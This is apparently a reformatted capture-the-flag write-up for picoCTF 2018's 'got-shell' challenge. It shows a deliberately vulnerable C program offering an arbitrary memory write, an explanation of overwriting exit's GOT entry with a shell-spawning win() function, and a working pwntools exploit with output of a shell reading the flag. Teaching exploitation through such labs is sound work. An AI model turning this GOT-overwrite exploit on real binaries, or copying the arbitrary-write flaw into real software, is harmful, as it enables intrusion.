# got-shell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CD67CCEBFFE24C72`
> Repository: Dvd848/CTFs
> Original path: 2018_picoCTF/got-shell.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/got-shell.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** picoCTF
**Difficulty:** 

## Description

Can you authenticate to this service and get the flag?

## Concept

Can you authenticate to this service and get the flag?

## Objective

Reproduce the documented solution for got-shell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description:
- Solution:

## Tools

python, pwntools

## Phases

### analysis: Description:

Can you authenticate to this service and get the flag?

```c
#include 
#include 
#include 
#include 
#include 

void win() {
  system("/bin/sh");
}

int main(int argc, char **argv) {

  setvbuf(stdout, NULL, _IONBF, 0);

  char buf[256];
  
  unsigned int address;
  unsigned int value;

  puts("I'll let you write one 4 byte value to memory. Where would you like to write this 4 byte value?");

  scanf("%x", &address);

  sprintf(buf, "Okay, now what value would you like to write to 0x%x", address);
  puts(buf);
  
  scanf("%x", &value);

  sprintf(buf, "Okay, writing 0x%x to 0x%x", value, address);
  puts(buf);

  *(unsigned int *)address = value;

  puts("Okay, exiting now...\n");
  exit(1);
  
}
```

### exploitation: Solution:

The program kindly allows us to write an arbitrary DWORD to an arbitrary address. With this write, we are supposed to be able to access the flag. Luckily, we have a function (win()) that when called, will give us a shell. So, we just need to find a way to call it. To do that, we'll override the .got.plt entry for exit with the address of win. Then, when the program wants to call exit, it will jump to the the overridden entry and execute win instead. A good explanation about what is the .got.plt

```python
from pwn import *

PROGRAM = "./auth"

e = ELF(PROGRAM)

r = remote("2018shell3.picoctf.com", 54664)
log.info("Address of 'exit' .got.plt entry: {}".format(hex(e.got['exit'])))
log.info("Address of 'win': {}".format(hex(e.symbols['win'])))
r.sendlineafter("Where would you like to write this 4 byte value?", hex(e.got['exit']))
print r.recvline()
r.sendline(hex(e.symbols['win']))

r.interactive()
```

**Expected:** root@kali:/media/sf_CTFs/pico/got-shell# python exploit.py
[*] '/media/sf_CTFs/pico/got-shell/auth'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
[+] Opening connection to 2018shell3.picoctf.com on port 54664: Done
[*] Address of 'exit' .got.plt entry: 0x804a014
[*] Address of 'win': 0x804854b

[*] Switching to interactive mode
Okay, now what value would you like to write to 0x804a014
Okay, writing 0x804854b to 0x804a014
Okay, exiting now...

$ ls
auth
auth.c
flag.txt
xinet_startup.sh
$ cat flag.txt
<REDACTED_FLAG>
$ exit
timeout: the monitored command dumped core
[*] Got EOF while reading in interactive
$
$
[*] Closed connection to 2018shell3.picoctf.com port 54664
[*] Got EOF while sending in interactive

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_picoCTF/got-shell.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/got-shell.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
